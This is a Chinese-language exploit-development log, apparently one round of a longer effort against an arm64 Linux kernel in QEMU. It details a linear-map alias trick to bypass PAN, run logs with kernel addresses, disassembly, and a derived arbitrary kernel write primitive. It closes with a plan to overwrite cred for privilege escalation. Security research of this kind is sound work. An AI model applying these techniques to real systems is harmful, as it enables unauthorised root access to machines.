# 第 33 轮：线性映射别名打通"地址已知 ∩ 内容可控"，walk 干净走完

## 一、此前的死结

四轮下来，所有候选对象都在"地址已知"和"内容可控"之间二选一：

| 对象 | 地址已知 | 内容可控 |
|---|---|---|
| 内核栈 | ❌ | ✅ |
| 用户内存（user VA） | ✅ | ✅ 但被 PAN 拦住 |
| 静态 `.data` | ✅ | ❌ |
| `add_key` payload | ❌ | ✅ |
| `unix_sock` | ✅ | ❌ |

而 walk 需要的 `A` 必须两者兼有。

## 二、关键想法：同一物理页的内核别名

一个匿名 `mmap` 页，除了我们熟悉的用户虚拟地址，**在同一块物理内存上还有一个
内核线性映射地址**：

```
user VA  --(页表)-->  物理页  <--(线性映射)-->  kernel VA
```

- 内容由我们写（用户 VA 侧）
- 地址是**内核地址**，PAN 不适用（PAN 只禁止 EL1 访问标为 EL0 的页，
  而通过线性映射访问同一物理页是正常的 EL1 访问）

于是两者落在同一个对象上。

## 三、算出这个别名（两个坑）

### 坑 1：先 fault 再读 pagemap

`/proc/self/pagemap` 对 root 暴露真实 PFN（实测两次读一致：`0x42319`），
但**必须在页被真正填充之后读**，否则拿到 0。

### 坑 2：`PHYS_OFFSET` 不是 0

arm64 的映射关系是：

```
virt = (phys - PHYS_OFFSET) | PAGE_OFFSET
```

所以别名是 `linear_base + (phys - PHYS_OFFSET)`，**不是** `linear_base + phys`。

这个内核的 `PHYS_OFFSET = 0x40000000`（QEMU virt 在 RAM 下方留的窗口，
与之前读到的 `phystart_addr = 0x40000000` 一致）。

用 `lb + phys` 时内核在读 `*(A+0x10)` 得到 0（那个物理位置不是我们的页），
崩溃在 `0x38`；换成 `lb + (phys - 0x40000000)` 之后立刻成功。

## 四、实测：walk 完整走完，零 OOPS

`work/logs/al-po.log`：

```
[al] linear_base=0xffffffe2c0000000
[al] user page 0x7fb7a60000 pfn=0x42302 (recheck 0x42302, stable=1)
[al] phys=0x42302000 phys_off=0x40000000
     alias(raw)=0xffffffe302302000 alias(corrected)=0xffffffe2c2302000
[al] task_struct (init_task) = 0xffffff9b4f1f32c0
[al] verify user-side *(u+0x10)=0xffffffe2c2302100
[al] laid out: *(A+0x10)=0xffffffe2c2302100
               *(A+0x18)=0xffffff9b4f1f32c0
               *(T2+0x38)=0xffffffe2c2302000
[al] requeue=-1 errno=35
[al] RETURNED (no fault)
```

**`RETURNED (no fault)`**，整份日志里 `Unable to handle` / `Internal error`
出现 **0 次**。

对照：用 `lb + phys` 的版本在同一位置崩 `0x38`。差别只在 `PHYS_OFFSET`。

## 五、这解决了什么

第 32 轮反汇编得出的 `A` 字段要求，现在全部可以满足：

| `A` 内偏移 | 要求 | 现在怎么满足 |
|---|---|---|
| `+0x10` | 写目标基址，其 `+0x18` 可写 | 我们页里写任意值 |
| `+0x18` | 真实 `task_struct` 指针 | `init_task`（`/proc/kallsyms` 可读） |
| `+0x38` | = `A`（满足 `brk` 断言） | 我们页里写 `A` 自己 |

而且**不需要内核栈地址**，因此：

- 不需要 OOPS 泄露（不会杀死任务、不会 RCU stall）
- 不需要跨 boot 预测
- 一次 boot 内可以反复尝试（因为没有崩溃）

这同时废掉了前两轮那三条"全部证伪"路线所构成的死结。

## 六、下一步（路线已经清晰）

有了 `A`（我们自己的别名页），第 32 轮那条写指令就可用：

```asm
+0x4c0  bl   rb_erase_cached     ; 对 A 处的 rb_node 做删除，按树规则写指针
+0x4c4  str  x24, [x27, #24]     ; *(*(A+0x10)+0x18) = waiter->lock
```

于是可以写出**任意 8 字节到任意内核地址**：

```
在别名页里设 *(A+0x10) = target - 0x18
则 str x24,[x27,#24] 执行  *(target) = A
```

`target` 可以是任意内核地址，`A` 是我们页的别名地址（一个我们知道的值）。
剩下的工作：

1. 确认 `rb_erase_cached(A)` 不会在我们精心构造的 `A` 上跑飞
   （`A+8`/`A+0x10` 会被当成 `rb_right`/`rb_left`）
2. 用这条写原语改 `cred`（或把 `cred` 指向 `init_cred`）
3. 走完提权链
